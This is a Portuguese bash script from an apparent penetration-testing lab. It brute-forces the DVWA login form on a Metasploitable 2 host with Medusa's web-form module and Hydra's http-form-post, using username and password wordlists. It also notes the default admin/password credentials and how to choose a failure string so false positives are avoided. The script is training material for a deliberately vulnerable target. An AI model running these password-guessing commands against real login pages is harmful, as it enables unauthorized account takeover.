#!/usr/bin/env bash
# =============================================================
# Cenário 2 — Força bruta em formulário web (DVWA)
# Alvo: DVWA embutido no Metasploitable 2 -> http://192.168.128.2/dvwa/
# Login real do DVWA: admin / password
# =============================================================
#
# ATENÇÃO — O MÓDULO CERTO É "web-form", NÃO "http".
# O módulo `-M http` do Medusa faz autenticação HTTP Basic/NTLM
# (aquela janelinha do navegador), e NÃO entende formulários HTML.
# Se você usar `-M http` com opções -m PAGE:/FORM:/FAIL=, o Medusa
# responde "WARNING: Invalid method" e, como a página /dvwa/login.php
# sempre devolve HTTP 200, ele marca TODO usuário:senha como [SUCCESS].
# Isso é um FALSO POSITIVO: um login de formulário nunca é validado
# por HTTP Basic. Use o módulo web-form abaixo.
#
# Uso: ./03_dvwa_web.sh

ALVO="192.168.128.2"
USUARIOS="../wordlists/usuarios.txt"
SENHAS="../wordlists/senhas.txt"

# -------------------------------------------------------------
# Opção A — Medusa com o módulo web-form (mantém a ferramenta do desafio)
# -------------------------------------------------------------
# FORM        -> caminho do formulário
# FORM-DATA   -> método (post) e os campos; ^USER^ e ^PASS^ são substituídos
# DENY-SIGNAL -> texto que SÓ aparece quando o login FALHA
echo "[*] Opção A — Medusa (web-form)"
medusa -h "$ALVO" -U "$USUARIOS" -P "$SENHAS" -M web-form \
  -m FORM:"/dvwa/login.php" \
  -m FORM-DATA:"post?username=^USER^&password=^PASS^&Login=Login" \
  -m DENY-SIGNAL:"Login failed" \
  -t 4

# -------------------------------------------------------------
# Opção B — Hydra (a mais confiável para formulários POST)
# -------------------------------------------------------------
# A string após o último ":" é o sinal de FALHA (F=).
echo
echo "[*] Opção B — Hydra (http-form-post)"
hydra "$ALVO" http-form-post \
  "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed" \
  -l admin -P "$SENHAS" -t 4 -V

# -------------------------------------------------------------
# COMO DESCOBRIR O SINAL DE FALHA CORRETO (DENY-SIGNAL / F=)
# -------------------------------------------------------------
# 1. No DVWA, faça UM login errado de propósito no navegador.
# 2. Veja o texto que aparece (ex.: "Login failed") -> esse é o sinal.
# 3. Um resultado CERTO encontra só admin:password. Se "achar" TODAS
#    as senhas, o sinal de falha está errado -> é falso positivo.
